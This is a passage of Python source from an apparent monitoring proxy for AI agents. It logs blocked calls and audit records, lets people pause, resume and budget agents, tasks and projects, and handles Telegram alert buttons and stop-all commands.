        """Wait before answering a refusal the task has already had several times this minute. SDKs honour
        x-should-retry: false; a hand-written loop that does not gets slower answers instead of a busy loop."""
        limit = self.settings.retry_slowdown_s
        if ctx.refusals <= _REFUSALS_FREE or limit <= 0 or ctx.guard.customer_reply \
                or self._held_back >= _HELD_BACK_MAX:
            return
        self._held_back += 1
        try:
            await asyncio.sleep(min(limit, 0.5 * 2 ** (ctx.refusals - _REFUSALS_FREE - 1)))
        finally:
            self._held_back -= 1

    async def _persist_block(self, ctx: CallContext, block: Block) -> None:
        await self._ensure_actor_session(ctx)
        reason = block.message[:500] + (" · Customer reply sent." if ctx.guard.customer_reply else "")
        await self.repo.add_action({"session_id": ctx.session_id, "actor_id": ctx.actor_id, "kind": "reject",
                                    "by": "gate", "reason": reason, "rule_id": block.rule_id,
                                    "latency_ms": round(ctx.gate_ms, 3)})
        await self.repo.meter_add(now_ms(), ctx.actor_id, blocked=1)
        if block.rule_id == "X09" or block.code == "credential_leak":  # compliance refusals: tamper-evident log
            rule = block.rule_id or "X09"
            label = "credential_leak" if block.code == "credential_leak" else "personal_data"  # D4B2-P2-04
            await self.repo.audit("rule", "refused", {"session": ctx.session_id, "rule": rule,
                                                      "reason": mask(block.message, limit=300),
                                                      "policy": ctx.guard.version()})
            now = time.time()
            if now - self._refused_alerted.get(ctx.session_id, 0.0) >= 600:  # one alert per task per 10 minutes
                if len(self._refused_alerted) > 5000:
                    self._refused_alerted = {k: t for k, t in self._refused_alerted.items() if 0 <= now - t < 600}
                self._refused_alerted[ctx.session_id] = now
                self.spawn(self.send_alert(Alert(
                    kind="refused", agent=ctx.actor_name, label=label, rule_id=rule,
                    rule_name=RULES[rule]["name"], summary=f"Refused a call that contained {block.detail or 'personal data'}",
                    session_id=ctx.session_id, signal_id=None, spent_usd=self.engine.state(ctx.session_id).total_cost,
                    saved_usd=0.0, kill_ms=round(ctx.gate_ms, 3),
                    dashboard_url=f"{self.settings.dashboard_url}/sessions/{ctx.session_id}", project=ctx.project,
                ), session_id=ctx.session_id))
        self.publish({"type": "block", "session_id": ctx.session_id, "agent": ctx.actor_name, "code": block.code})

    # ------------------------------------------------------------------ persistence
    def _title(self, ctx: CallContext) -> str | None:
        """A task's name: the first words the person typed, not the notes an agent puts before them."""
        if self.settings.record_level < 1:
            return None
        typed = what_was_typed(ctx.request.first_user_text) or what_was_typed(ctx.request.new_user_text)
        return mask(" ".join(typed.split()), limit=90).strip() or None

    async def _ensure_actor_session(self, ctx: CallContext) -> None:
        if ctx.actor_id not in self.known_actors:
            await self.repo.upsert_actor(ctx.actor_id, ctx.actor_name, tool=ctx.tool, billing=ctx.billing,
                                         machine=ctx.machine)
            self.known_actors.add(ctx.actor_id)
        if ctx.session_id not in self.known_sessions:
            title = self._title(ctx)
            await self.repo.upsert_session(ctx.session_id, ctx.actor_id, provider=ctx.provider,
                                           model=ctx.request.model, title=title,
                                           equiv_cost=ctx.billing == "subscription",
                                           meta={"project": ctx.project} if ctx.project else {}, project=ctx.project)
            self.known_sessions.add(ctx.session_id)
            self.session_actor[ctx.session_id] = ctx.actor_id

    def _persist(self, ctx: CallContext, record: dict[str, Any], decisions: list, light: str,
                 kill_ms: float) -> None:
        """Queue the call for the batch writer: the step, its task's running totals and today's meter are
        written in one transaction (with the agent and task the first time they are seen)."""
        item = StepWrite(step=record, actor_id=ctx.actor_id, light=light)
        if ctx.actor_id not in self.known_actors:
            item.actor = {"actor_id": ctx.actor_id, "name": ctx.actor_name, "tool": ctx.tool, "billing": ctx.billing,
                          "machine": ctx.machine}
            self.known_actors.add(ctx.actor_id)
        if ctx.session_id not in self.known_sessions:
            title = self._title(ctx)
            item.session = {"session_id": ctx.session_id, "actor_id": ctx.actor_id, "provider": ctx.provider,
                            "model": ctx.request.model, "title": title, "equiv_cost": ctx.billing == "subscription",
                            "meta": {"project": ctx.project} if ctx.project else {}, "project": ctx.project}
            self.known_sessions.add(ctx.session_id)
            self.session_actor[ctx.session_id] = ctx.actor_id
        events: list[dict[str, Any]] = []
        loud = []
        for d, disposition, saved in decisions:
            # every signal is written with its call; what follows a stop or an alert runs after that write
            row = self._signal_row(ctx, record, d, disposition)
            item.signals = item.signals or []
            item.signals.append(row)
            if disposition in ("logged", "also", "approved"):
                events.append(self._signal_event(ctx, d, disposition, saved, kill_ms))
            else:
                loud.append((d, disposition, saved, row["id"]))
        events.append({"type": "step", "session_id": ctx.session_id, "agent": ctx.actor_name,
                       "cost_usd": record["cost_usd"], "light": light, "status": record["status_code"]})
        after = None
        if loud or ctx.session_id in self.paused_sessions:
            async def after() -> None:
                await self._persist_decisions(ctx, record, loud, kill_ms)
        self._enqueue(("step", item, after, events))

    def _signal_row(self, ctx: CallContext, record: dict[str, Any], d: Any, disposition: str) -> dict[str, Any]:
        return {"id": new_id("sg_"), "created_ms": now_ms(), "session_id": ctx.session_id, "step_id": record["id"],
                "actor_id": ctx.actor_id, "label": d.label, "rule_id": d.rule_id, "severity": d.severity,
                "source": "rule", "suspected": d.suspected, "summary": d.summary,
                "evidence": d.evidence if self.settings.record_level >= 1 else None, "disposition": disposition,
                "feedback": None}

    @staticmethod
    def _signal_event(ctx: CallContext, d: Any, disposition: str, saved: float, kill_ms: float) -> dict[str, Any]:
        return {"type": "signal", "session_id": ctx.session_id, "agent": ctx.actor_name, "label": d.label,
                "rule_id": d.rule_id, "severity": d.severity, "summary": d.summary, "disposition": disposition,
                "saved_usd": saved, "kill_ms": round(kill_ms, 3)}

    async def _persist_decisions(self, ctx: CallContext, record: dict[str, Any], decisions: list,
                                 kill_ms: float) -> None:
        """After a call and its signals are written: stop records, audit, alerts, the saved amount."""
        paused = ctx.session_id in self.paused_sessions
        try:
            sess = (await self.repo.get_session(ctx.session_id) or {}) if (paused or not ctx.project) else {}
        except (DBAPIError, OSError) as e:  # the database does not answer: the stop is still told and written down later
            log.warning("could not read task %s: %r", ctx.session_id, e)
            sess = {}
        saved_total = 0.0
        stop_recorded = False
        for d, disposition, saved, sig_id in decisions:
            is_stop = disposition in ("paused", "blocked") and not stop_recorded
            if is_stop:
                stop_recorded = True
            if disposition in ("paused", "blocked") and is_stop:
                saved_total += saved
                await self.repo.add_action({"session_id": ctx.session_id, "actor_id": ctx.actor_id,
                                            "kind": "pause" if disposition == "paused" else "block", "by": "rule",
                                            "reason": d.summary, "rule_id": d.rule_id, "saved_usd": saved,
                                            "latency_ms": round(kill_ms, 3)})
                if d.scope == "actor" and d.rule_id not in GATE_HELD:
                    await self.repo.update_actor(ctx.actor_id, paused=True, pause_reason=d.summary)
                await self.repo.audit("rule", "paused" if disposition == "paused" else "blocked",
                                      {"session": ctx.session_id, "rule": d.rule_id, "saved_usd": saved,
                                       "reason": mask(d.summary, limit=300), "policy": ctx.guard.version()})
                self.paused_sessions.get(ctx.session_id) and setattr(self.paused_sessions[ctx.session_id], "signal_id", sig_id)
            elif disposition == "shadow":
                await self.repo.add_action({"session_id": ctx.session_id, "actor_id": ctx.actor_id,
                                            "kind": "shadow_block", "by": "rule", "reason": d.summary,
                                            "rule_id": d.rule_id, "saved_usd": 0.0, "latency_ms": round(kill_ms, 3)})
            if disposition == "alerted":
                self._note_unanswered(ctx, d, sig_id)
            if disposition in ("paused", "blocked", "shadow", "alerted"):
                waiting = self.unanswered.get(ctx.session_id)
                self.spawn(self.send_alert(Alert(
                    pause_after_min=self.alert_timeout_min()
                    if disposition == "alerted" and waiting is not None and waiting.signal_id == sig_id else 0,
                    kind=disposition, agent=ctx.actor_name, label=d.label, rule_id=d.rule_id,
                    rule_name=RULES[d.rule_id]["name"], summary=d.summary, session_id=ctx.session_id,
                    signal_id=sig_id, spent_usd=self.engine.state(ctx.session_id).total_cost, saved_usd=saved,
                    kill_ms=kill_ms, dashboard_url=f"{self.settings.dashboard_url}/sessions/{ctx.session_id}",
                    project=ctx.project or (sess.get("meta") or {}).get("project"),
                    customer_reply=ctx.guard.customer_reply if disposition in ("paused", "blocked") else "",
                ), signal_id=sig_id, session_id=ctx.session_id))
            self.publish(self._signal_event(ctx, d, disposition, saved, kill_ms))
        if saved_total:
            await self.repo.add_saved(ctx.session_id, ctx.actor_id, record["created_ms"], saved_total)
        if paused and ctx.session_id in self.paused_sessions:
            reason = self.paused_sessions[ctx.session_id].reason
            if (sess.get("meta") or {}).get("pause_reason") != reason:
                await self.repo.update_session(ctx.session_id, meta={**(sess.get("meta") or {}), "pause_reason": reason})

    # ------------------------------------------------------------------ human actions
    async def pause_session(self, session_id: str, by: str, reason: str = "paused by a human") -> None:
        self.answered(session_id)
        self.paused_sessions[session_id] = PauseInfo(reason, by, None, now_ms())
        self.withdraw_approvals(by, session_id=session_id)
        await self.repo.update_session(session_id, status="paused", light="red")
        self.session_light[session_id] = "red"
        await self.repo.add_action({"session_id": session_id, "actor_id": self.session_actor.get(session_id),
                                    "kind": "pause", "by": by, "reason": reason})
        await self.repo.audit(by, "session_paused", {"session": session_id})
        self.publish({"type": "pause", "session_id": session_id})

    async def resume_session(self, session_id: str, by: str, *, extend_steps: int = 10) -> None:
        self.answered(session_id)
        self.paused_sessions.pop(session_id, None)
        self.engine.grant_grace(session_id, extend_steps)
        await self.repo.update_session(session_id, status="active")
        await self.repo.add_action({"session_id": session_id, "actor_id": self.session_actor.get(session_id),
                                    "kind": "resume" if extend_steps <= 10 else "extend", "by": by,
                                    "reason": f"resumed with {extend_steps} quiet steps"})
        await self.repo.audit(by, "session_resumed", {"session": session_id, "grace_steps": extend_steps})
        self.publish({"type": "resume", "session_id": session_id})

    async def calling_agent(self, actor_id: str) -> bool:
        """An agent whose first call is still under way, so it is not in the database yet: it is put there, as one
        added before its first call, so a pause or a budget set now is kept. False for a name that never called."""
        name = self.actor_names.get(actor_id)
        if name is None:
            return False
        await self.repo.upsert_actor(actor_id, name, tool=PRESET_TOOL)
        return True

    async def pause_actor(self, actor_id: str, by: str, reason: str = "paused by a human") -> None:
        self.answered(actor_id=actor_id)
        self.paused_actors[actor_id] = PauseInfo(reason, by, None, now_ms())
        self.withdraw_approvals(by, actor_id=actor_id)
        await self.repo.update_actor(actor_id, paused=True, pause_reason=reason)
        await self.repo.add_action({"actor_id": actor_id, "kind": "pause", "by": by, "reason": reason})
        await self.repo.audit(by, "agent_paused", {"agent": actor_id})
        self.publish({"type": "pause", "actor_id": actor_id})

    async def resume_actor(self, actor_id: str, by: str) -> None:
        self.answered(actor_id=actor_id)
        self.paused_actors.pop(actor_id, None)
        self.engine.forget_failures(actor_id=actor_id)  # a fresh start: earlier failures no longer count
        await self.repo.update_actor(actor_id, paused=False, pause_reason=None)
        await self.repo.add_action({"actor_id": actor_id, "kind": "resume", "by": by})
        await self.repo.audit(by, "agent_resumed", {"agent": actor_id})
        self.publish({"type": "resume", "actor_id": actor_id})

    # ------------------------------------------------------------------ projects (blast radius)
    def canonical_project(self, name: str | None) -> str | None:
        """One project, however a call capitalises it: `billing` is the `Billing` that is paused or has a budget,
        so a different case is not a way around them, nor is a letter of another alphabet that looks the same. The
        first spelling seen is kept."""
        if not name:
            return name
        key = same_name(name)
        known = self.project_case.get(key)
        if known is not None:
            return known
        for n in [*self.paused_projects, *(self.settings.project_budgets or {}), *self.cost_today_project]:
            if same_name(n) == key:
                name = n
                break
        else:
            name = latin(name, mixed_only=True)
        self.project_case[key] = name
        while len(self.project_case) > 5000:
            self.project_case.pop(next(iter(self.project_case)))
        return name

    def project_budget(self, name: str) -> float:
        budgets = self.settings.project_budgets or {}
        own = budgets.get(name)
        if own is None:
            own = next((v for k, v in budgets.items() if same_name(k) == same_name(name)), None)
        return float(own) if own is not None else float(self.settings.project_daily_budget_usd or 0.0)

    async def _save_paused_projects(self) -> None:
        await self.repo.set_settings({"paused_projects": {
            n: {"reason": p.reason, "by": p.by, "rule_id": p.rule_id, "since_ms": p.since_ms}
            for n, p in self.paused_projects.items()}})

    async def pause_project(self, name: str, by: str, reason: str = "paused by a person") -> None:
        name = self.canonical_project(name) or name
        self.paused_projects[name] = PauseInfo(reason, by, None, now_ms())
        self.withdraw_approvals(by, project=name)
        await self._save_paused_projects()
        await self.repo.audit(by, "project_paused", {"project": name})
        self.publish({"type": "project_pause", "project": name})

    async def resume_project(self, name: str, by: str) -> None:
        name = self.canonical_project(name) or name
        self.paused_projects.pop(name, None)
        self.engine.forget_failures(project=name)
        for key, q in self.recent_pauses.items():
            if key.endswith(f"@{name}"):
                q.clear()  # a fresh start: earlier stops no longer count towards pausing it again
        await self._save_paused_projects()
        await self.repo.audit(by, "project_resumed", {"project": name})
        self.publish({"type": "project_resume", "project": name})

    async def set_project_budget(self, name: str, usd: float | None, by: str) -> None:
        budgets = dict(self.settings.project_budgets or {})
        if usd is None:
            budgets.pop(name, None)
        else:
            budgets[name] = float(usd)
        self.settings.project_budgets = budgets
        await self.repo.set_settings({"project_budgets": budgets})
        await self.repo.audit(by, "project_budget_set", {"project": name, "usd": usd})

    async def set_global_pause(self, on: bool, by: str) -> None:
        self.unanswered.clear()  # the person is looking at everything
        if on:
            self.global_pause = PauseInfo("panic button", by, None, now_ms())
            self.withdraw_approvals(by, everything=True)
            await self.repo.set_settings({"global_pause": {"reason": "panic button", "by": by, "since_ms": now_ms()}})
        else:
            self.global_pause = None
            await self.repo.set_settings({"global_pause": None})
        await self.repo.audit(by, "global_pause" if on else "global_resume", {})
        self.publish({"type": "global_pause", "on": on})

    async def preset_agent(self, name: str, config: dict[str, Any], by: str = "dashboard") -> str:
        """R2-03: an agent set up before its first call (its customer reply, budgets), under the name its calls will
        send in x-haltdog-agent. Its first call takes it over: tool, machine and billing come from that call."""
        name = clean_name(name)[:80]
        actor_id = slug(name)
        if await self.repo.get_actor(actor_id) is None:
            await self.repo.upsert_actor(actor_id, name, tool=PRESET_TOOL)
            await self.repo.audit(by, "agent_added", {"agent": actor_id, "name": name})
        self.actor_names.setdefault(actor_id, name)
        if config:
            await self.update_actor_config(actor_id, {**self.actor_cfg.get(actor_id, {}), **config}, by=by)
        return actor_id

    async def update_actor_config(self, actor_id: str, config: dict[str, Any], by: str = "dashboard") -> None:
        self.actor_cfg[actor_id] = config
        await self.repo.update_actor(actor_id, config=config)
        await self.repo.audit(by, "agent_rules_changed", {"agent": actor_id, "config": config})

    async def set_rule(self, rule_id: str, enabled: bool, mode: str, by: str = "dashboard") -> None:
        await self.repo.set_rule_config(rule_id, enabled=enabled, mode=mode)
        self.rule_configs = await self.repo.get_rule_configs()
        # the switch holds at once, also while the database can't be written
        self.rule_configs[rule_id] = {**self.rule_configs.get(rule_id, {}), "enabled": enabled, "mode": mode}
        await self.repo.audit(by, "rule_changed", {"rule": rule_id, "enabled": enabled, "mode": mode})
        if rule_pack.decided(self.rule_pack, rule_id, now_ms()):
            rule_pack.save(self.settings.data_dir, self.rule_pack)
        self.trial_rules = rule_pack.watching(self.rule_pack, self.rule_configs)
        self.write_hook_config()

    async def set_mode(self, mode: str, by: str = "dashboard") -> None:
        await self.update_settings({"mode": mode}, who=by)

    async def feedback(self, signal_id: str, value: str | None, by: str) -> None:
        sig = await self.repo.get_signal(signal_id)
        if sig:
            self.answered(sig.get("session_id"))
        await self.repo.set_signal_feedback(signal_id, value)
        await self.repo.audit(by, "signal_feedback", {"signal": signal_id, "feedback": value})

    # ------------------------------------------------------------------ alerts
    def channels(self) -> list[Any]:
        out: list[Any] = []
        s = self.settings
        if s.telegram_bot_token and s.telegram_chat_id:
            out.append(TelegramChannel(self._alert_client, s.telegram_bot_token, s.telegram_chat_id, s.telegram_api_base))
        if s.webhook_url:
            out.append(WebhookChannel(self._alert_client, s.webhook_url, s.webhook_secret))
        for factory in self.extra_channels:
            try:
                ch = factory(self)
            except Exception:
                log.warning("an add-on alert channel failed to start", exc_info=True)
                continue
            if ch is not None:
                out.append(ch)
        return out

    async def send_alert(self, alert: Alert, *, signal_id: str | None = None, session_id: str | None = None) -> list[tuple[str, bool, str]]:
        now = time.time()
        alert.currency, alert.aud_per_usd = self.settings.currency, self.settings.aud_per_usd
        alert.reset_at = self.midnight_words()
        if alert.kind != "test":
            recent = [t for t in self._alert_times if 0 <= now - t < 60]
            if len(recent) >= 20:
                return []
            self._alert_times.append(now)
        results = []
        for ch in self.channels():
            wants = getattr(ch, "wants", None)
            if callable(wants) and not wants(alert):  # an add-on channel set to skip this kind of alert
                continue
            name = "telegram" if isinstance(ch, TelegramChannel) else \
                "webhook" if isinstance(ch, WebhookChannel) else str(getattr(ch, "name", "add-on"))[:40]
            try:
                ok, detail = await ch.send(alert)
            except Exception as exc:  # an add-on's channel: one failing channel never stops the others
                ok, detail = False, f"failed: {exc.__class__.__name__}"
            results.append((name, ok, detail))
            await self.repo.add_alert_log(name, ok, f"{alert.kind}: {alert.summary} -> {detail}",
                                          signal_id=signal_id, session_id=session_id)
        return results

    def restart_poller(self) -> None:
        if self._poller:
            self._poller.cancel()
            self._poller = None
        s = self.settings
        if s.telegram_poll and s.telegram_bot_token and s.telegram_chat_id:
            self._poller = asyncio.create_task(self._poll_telegram())

    async def _poll_telegram(self) -> None:
        ch = TelegramChannel(self._alert_client, self.settings.telegram_bot_token, self.settings.telegram_chat_id,
                             self.settings.telegram_api_base)
        offset = 0
        while True:
            try:
                updates = await ch.get_updates(offset)
                for upd in updates:
                    offset = max(offset, upd["update_id"] + 1)
                    await self.handle_telegram_update(ch, upd)
            except asyncio.CancelledError:
                raise
            except Exception as exc:  # network blips: back off and retry
                log.warning("telegram poll failed: %s", redact(exc, ch.token))
                await asyncio.sleep(5)

    def _press_once(self, key: str) -> bool:
        """True the first time a button is pressed (checked and noted with no await between, so two presses arriving
        together cannot both pass). Kept two days."""
        now = time.time()
        if len(self._pressed) > 500:
            self._pressed = {k: v for k, v in self._pressed.items() if now - v < 2 * 86400}
        if key in self._pressed:
            return False
        self._pressed[key] = now
        # kept in the database too (D4B1-P1-04): pressing ➕ again after a restart must not add twice
        self.spawn(self.repo.set_settings({"pressed_buttons": dict(self._pressed)}))
        return True

    async def _button_done(self, ch: Any, cq: dict[str, Any], label: str) -> None:
        """Swap the alert's Resume/➕ row for a label saying what was done, so nobody presses it again."""
        msg = cq.get("message") or {}
        rows = ((msg.get("reply_markup") or {}).get("inline_keyboard")) or []
        if not msg.get("message_id") or not rows:
            return
        kept = [[b for b in row if not str(b.get("callback_data", "")).startswith(("hd:r:", "hd:b:", "hd:x:", "hd:g:"))]
                for row in rows]
        markup = {"inline_keyboard": [[{"text": label, "callback_data": "hd:done:0"}]] + [r for r in kept if r]}
        try:
            await ch.call("editMessageReplyMarkup", {"chat_id": (msg.get("chat") or {}).get("id"),
                                                     "message_id": msg["message_id"], "reply_markup": markup})
        except Exception:  # noqa: BLE001 - an old message may no longer be editable; the reply still says it
            log.debug("could not update the alert's buttons", exc_info=True)

    async def handle_telegram_update(self, ch: TelegramChannel, upd: dict[str, Any]) -> str | None:
        cq = upd.get("callback_query")
        if cq:
            chat = str(((cq.get("message") or {}).get("chat") or {}).get("id", ""))
            if chat != str(self.settings.telegram_chat_id):
                return None  # only the configured chat can press buttons
            data = cq.get("data", "")
            parts = data.split(":")
            reply = "Unknown action"
            if len(parts) == 3 and parts[0] == "hd" and parts[1] in ("al", "dn"):
                res = self.decide_approval(parts[2], parts[1] == "al", "telegram")
                reply = ("Allowed once." if parts[1] == "al" else "Denied. It was not run.") if res == "ok" \
                    else "Open the dashboard to read every call before allowing it." if res == "unseen" \
                    else self.approvals[parts[2]].wants if res == "wants" \
                    else "Too late: this request has expired or was already answered."
            elif len(parts) == 3 and parts[0] == "hd" and parts[1] == "done":
                reply = "Already done."
            elif len(parts) == 3 and parts[0] == "hd":
                verb, sig_id = parts[1], parts[2]
                sig = await self.repo.get_signal(sig_id)
                once = verb in ("b", "x", "g")  # D3-P1-06: one ➕ per alert, however many times it is pressed
                if sig and once and not self._press_once(f"{verb}:{sig_id}"):
                    reply = "Already given 10 more steps." if verb == "x" else "Already added for this stop."
                    sig = None
                if sig:
                    sid = sig["session_id"]
                    if verb == "r":
                        await self.resume_session(sid, "telegram")
                        if sig.get("actor_id") in self.paused_actors:
                            await self.resume_actor(sig["actor_id"], "telegram")
                        reply = "Resumed. Loop rules stay quiet for 10 steps."
                    elif verb == "x":
                        await self.resume_session(sid, "telegram", extend_steps=10)
                        reply = "Resumed for 10 more steps."
                        await self._button_done(ch, cq, "✅ 10 more steps · resumed")
                    elif verb == "b" and sig.get("actor_id"):
                        await self.add_budget_today(sig["actor_id"], 5.0, "telegram")
                        await self.resume_session(sid, "telegram")
                        if sig["actor_id"] in self.paused_actors:
                            await self.resume_actor(sig["actor_id"], "telegram")
                        five = "$5" if self.settings.currency == "USD" else "US$5"
                        reply = f"Added {five} to today's budget and resumed."
                        await self._button_done(ch, cq, f"✅ {five} added · resumed")
                    elif verb == "g":
                        # B06: the total for all agents, for today only; every agent runs again (nothing was paused)
                        await self.add_global_budget_today(self.GLOBAL_BONUS_USD, "telegram")
                        add = self.money(self.GLOBAL_BONUS_USD)
                        reply = (f"Added {add} to today's total budget (now {self.money(self.global_budget_today())}). "
                                 f"Every agent can run again.")
                        await self._button_done(ch, cq, f"✅ {add} added to today's total")
                    elif verb == "go" and sig.get("actor_id"):
                        # U02: the person says the agent may go ahead after all (as "Let it go ahead" in the dashboard)
                        actor, project = self.said_waiting.get(sid) or (sig["actor_id"], None)
                        if project is None:  # forgotten (idle, restarted): the task's own project, never all
                            sess = await self.repo.get_session(sid) or {}
                            project = str((sess.get("meta") or {}).get("project") or "")
                        self.answered(sid)
                        if self.clear_instruction(actor, project):
                            await self.repo.audit("telegram", "instruction_cleared",
                                                  {"agent": actor, "project": project or None})
                            reply = "It can go ahead. Its next try runs."
                        else:
                            reply = "Nothing is held now."
                    elif verb == "k":
                        await self.feedback(sig_id, "correct", "telegram")
                        reply = "It stays held. Sleep well." if sig.get("rule_id") == "U02" else "It stays stopped. Sleep well."
                    elif verb == "p":
                        await self.pause_session(sid, "telegram")
                        reply = "Paused."
                    elif verb in ("ok", "no"):
                        await self.feedback(sig_id, "correct" if verb == "ok" else "incorrect", "telegram")
                        reply = "Thanks, feedback saved."
            await ch.call("answerCallbackQuery", {"callback_query_id": cq.get("id"), "text": reply})
            return reply
        msg = upd.get("message") or {}
        if str((msg.get("chat") or {}).get("id", "")) != str(self.settings.telegram_chat_id):
            return None
        text = (msg.get("text") or "").strip().lower()
        if text in ("/stopall", "/panic"):
            await self.set_global_pause(True, "telegram")
            await ch.send_text("🛑 All connected agents paused. Send /resumeall to resume.")
            return "paused all"
        if text == "/resumeall":
            await self.set_global_pause(False, "telegram")
            await ch.send_text("▶️ All agents resumed.")
            return "resumed all"
        if text in ("/status", "/start"):
            m = await self.repo.meter_for(day_of(now_ms()))
            await ch.send_text(
                f"<b>{brand.NAME} today</b>\nRequests: {m.get('requests', 0)}\n"
                f"Spend: {self.money(float(m.get('cost_usd') or 0))}\nBlocked: {m.get('blocked', 0)}\n"
                f"Saved (est.): {self.money(float(m.get('saved_usd') or 0))}\n"
                f"Paused tasks: {len(self.paused_sessions)}\n\n/stopall pauses every agent.")
            return "status"
        return None
